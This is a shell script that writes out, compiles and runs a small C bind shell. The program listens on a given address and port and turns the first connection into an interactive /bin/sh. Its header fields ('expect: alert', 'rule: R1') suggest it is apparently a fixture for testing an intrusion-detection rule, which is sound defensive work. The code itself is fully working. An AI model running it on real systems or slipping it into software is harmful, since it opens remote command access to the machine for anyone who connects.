#!/bin/sh
# @file c-bind.sh
# @brief A small compiled program listens, accepts one connection and becomes sh on it.
# @author Santiago Caicedo
#
# source: the classic C bind shell
# mode: bind-tcp
# needs: cc
# expect: alert
# rule: R1
# severity: critical

dir=$(mktemp -d) || exit 1
cat > "$dir/bind.c" <<'EOF'
#include <arpa/inet.h>
#include <netinet/in.h>
#include <stdlib.h>
#include <sys/socket.h>
#include <unistd.h>

int main(int argc, char **argv)
{
	struct sockaddr_in addr = { .sin_family = AF_INET };
	int one = 1, conn, fd = socket(AF_INET, SOCK_STREAM, 0);

	if (argc != 3)
		return 2;
	addr.sin_port = htons(atoi(argv[2]));
	inet_pton(AF_INET, argv[1], &addr.sin_addr);
	setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0 || listen(fd, 1) != 0)
		return 1;
	conn = accept(fd, NULL, NULL);
	if (conn < 0)
		return 1;
	dup2(conn, 0);
	dup2(conn, 1);
	dup2(conn, 2);
	execl("/bin/sh", "sh", "-i", (char *)NULL);
	return 1;
}
EOF
cc -o "$dir/bind" "$dir/bind.c" || exit 1
exec "$dir/bind" "$1" "$2"
